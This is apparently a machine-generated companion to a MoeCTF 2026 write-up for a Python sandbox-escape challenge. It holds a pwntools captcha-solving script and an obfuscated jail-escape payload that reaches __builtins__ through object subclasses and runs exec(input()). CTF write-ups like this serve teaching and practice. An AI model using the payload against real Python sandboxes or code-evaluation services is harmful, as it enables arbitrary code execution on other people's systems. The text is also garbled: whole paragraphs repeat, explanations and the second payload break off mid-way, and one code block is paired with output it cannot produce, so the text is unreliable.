# MoeCTF 2026 SandBox Official Write Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B7EB0659CE9DFE74`
> Repository: XDSEC/MoeCTF_2026
> Original path: official_writeups/sandbox/Writeup.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/official_writeups/sandbox/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

请查阅入门指北 此外，使用 nc or ncat 命令连接到题目服务器时，实际上是启动了一个在服务器上运行的特殊 Python 程序（即题目源码）。nc or ncat 在此充当了一个网络桥梁，它将你本地终端里的输入，直接传递给了服务器上那个 Python 程序的标准输入流 (input() 函数)；同时，也将该程序的标准输出流 (如 print 的结果) 返回给你的终端。 因此，你看到的提示符“Give me your code:”和后续的交互，都发生在这个远程的 Python 程序进程中。

## Concept

请查阅入门指北 此外，使用 nc or ncat 命令连接到题目服务器时，实际上是启动了一个在服务器上运行的特殊 Python 程序（即题目源码）。nc or ncat 在此充当了一个网络桥梁，它将你本地终端里的输入，直接传递给了服务器上那个 Python 程序的标准输入流 (input() 函数)；同时，也将该程序的标准输出流 (如 print 的结果) 返回给你的终端。 因此，你看到的提示符“Give me your code:”和后续的交互，都发生在这个远程的 Python 程序进程中。

## Objective

Reproduce the documented solution for MoeCTF 2026 SandBox Official Write Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 验证码脚本
- Payload
- Explain
- Explain (command 2)

## Tools

netcat, python, pwntools

## Phases

### analysis: 验证码脚本

此处讲解下这个验证码脚本。 pwntools 是一个专门为 CTF 设计的 Python 库, 方便 CTFer 自动化处理网络连接题目。 脚本中的 from pwn import * 便是从 pwntools 这个库中导入所有工具, 引入了很多我们方便使用的 function 和 class。 我们重点讲讲这里的网络交互处理 p = remote(HOST,PORT) 创建了一个远程连接对象，同时我们把这个对象赋予了一个简单的名字 p, 方便我们后续写代码。此后所有的发送，接收数据，我们只需要对 p 这个对象进行操作即可。 p.recvuntil(b'continue: ') 这一行会让脚本一直接收远程发送过来的数据，直到遇到我们给他的模式字符串，这里是 continue: 为止。这一行的 b 前缀表示这是一个字节串 (bytes) 类型, 因为接收发送的原始数据都是字节的形式。p.recvuntil 的返回值自然也就是字节串形式，因此要转回字符串，我们需要对他进行 decode() 处理。 p.sendline 这一行便是发送数据，它会在我们提供给它的数据后自动加上一个换行符 \n

```python
from pwn import *
import re

HOST = '127.0.0.1'
PORT = 1437
remote_on = True
p = remote(HOST,PORT) if remote_on else process(['python','./wrapper.py'])

def check() -> None:
    data = p.recvuntil(b'continue: ').decode()
    if '+' in data:
        pattern = r"'([^']+)'\+'([^']+)'"
        matches = re.search(pattern,data)
        s1 = matches.group(1)
        s2 = matches.group(2)
        answer = s1 + s2
    elif 'reverse' in data:
        pattern = r"'([^']+)'"
        matches = re.search(pattern,data)
        org = matches.group(1)
        answer = org[::-1]
    else:
        log.failure('Bad Send')
        return
    p.sendline(answer.encode())
    log.success(f'Send {answer}!')

if remote_on:
    check()
```

### analysis: Payload

不含特定class位置： ps : 此处稍微排版方便阅读，实际提交时无空格，无换行

**Expected:** [
d:=[]._＿doc_＿._＿doc_＿,
c:=d[8],h:=d[106],
r:=d[2],
obj:=cat,
[
    []
        for [obj._＿class_＿._＿getitem_＿] in [[
            [ [+obj] 
                for[obj._＿class_＿._＿pos_＿] in [[ []._＿class_＿._＿mro_＿[1]._＿subclasses_＿]] 
            ] [0][0][155]._＿init_＿._＿builtins_＿[c+h+r]
        ]]
],
exp:=obj[101]+obj[120]+obj[101]+obj[99]+obj[40]+obj[105]+obj[110]+obj[112]+obj[117]+obj[116]+obj[40]+obj[41]+obj[44]+obj[123]+obj[34]+obj[95]+obj[95]+obj[98]+obj[117]+obj[105]+obj[108]+obj[116]+obj[105]+obj[110]+obj[115]+obj[95]+obj[95]+obj[34]+obj[58]+obj[109]+obj[98]+obj[125]+obj[41],
si:=obj[105]+obj[110]+obj[112]+obj[117]+obj[116],
se:=obj[101]+obj[120]+obj[101]+obj[99],
mb:=[
    [+obj] 
        for [obj._＿class_＿._＿pos_＿] in [[ []._＿class_＿._＿mro_＿[1]._＿subclasses_＿ ]]
][0][0][155]._＿init_＿._＿builtins_＿,
exec:=mb[se],
input:=mb[si],
[obj[exp]for[obj._＿class_＿._＿getitem_＿]in[[exec]]]
]
...
[
obj:=cat,
doc:=[]._＿doc_＿._＿doc_＿,
swrap:=doc[84]+doc[2]+doc[76]+doc[149],
sclose:=doc[8]+doc[208]+doc[4]+doc[0]+doc[7],
schr:=doc[8]+doc[106]+doc[2],
sub:=[
    [+obj]
    for [obj._＿class_＿._＿pos_＿] in [[[]._＿class_＿._＿base_＿._＿subclasses_＿]]
][0][0],
wr := [
    [c][0]
    for [bak] in [[sub]

### analysis: Explain

分析源码，源码可以看作一个小 vm ，不过有一些特殊限制。 1. 寄存器限制在6个，且初始化为 None 2. get 方法可以获取寄存器的属性，但是属性的名称长度不能超过8, 而且原寄存器会被覆盖。 3. call 方法能且只能选取一个寄存器作为参数，也就是说，我们只能实现一参函数调用。 我们先需要像办法获取 object，正常而言，我们可以通过 None.class.base 去进行获取 但问题在于，class 这个属性，它不多不少，恰好超长度了，有9个字符 我们需要了解的是 Python 中的一个奇妙属性 self 查看 Python 文档关于 self 属性的描述 但文档也说明了，method.self 引用方法绑定到的类实例对象，但继续阅读，其实也会发现不一定是实例，也可以是类本身。 对于下面的代码，我们将说明这一至关重要的一点 当我们实例化这个类，执行 dog = Dog('name') 时，我们会看到输出 new 在实例诞生之前即调用，理论上没实例可以供他作用，因此其 self 绑定到的是 cls 参数，也就是说，调用 obj.new.self 会绑定到 obj.clas

```python
class Dog:
    def __init__(self,name):
        print('creating!')
        self.name = name
    
    def __new__(cls,*args,**kweargs):
        print('new!')
        instance = super().__new__(cls)
        return instance
```

**Expected:** new!
creating!

### analysis: Explain (command 2)

分析源码，源码可以看作一个小 vm ，不过有一些特殊限制。 1. 寄存器限制在6个，且初始化为 None 2. get 方法可以获取寄存器的属性，但是属性的名称长度不能超过8, 而且原寄存器会被覆盖。 3. call 方法能且只能选取一个寄存器作为参数，也就是说，我们只能实现一参函数调用。 我们先需要像办法获取 object，正常而言，我们可以通过 None.class.base 去进行获取 但问题在于，class 这个属性，它不多不少，恰好超长度了，有9个字符 我们需要了解的是 Python 中的一个奇妙属性 self 查看 Python 文档关于 self 属性的描述 但文档也说明了，method.self 引用方法绑定到的类实例对象，但继续阅读，其实也会发现不一定是实例，也可以是类本身。 对于下面的代码，我们将说明这一至关重要的一点 当我们实例化这个类，执行 dog = Dog('name') 时，我们会看到输出 new 在实例诞生之前即调用，理论上没实例可以供他作用，因此其 self 绑定到的是 cls 参数，也就是说，调用 obj.new.self 会绑定到 obj.clas

```python
class Test:
    pass

test = Test()
```

**Expected:** new!
creating!

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `official_writeups/sandbox/Writeup.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/official_writeups/sandbox/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
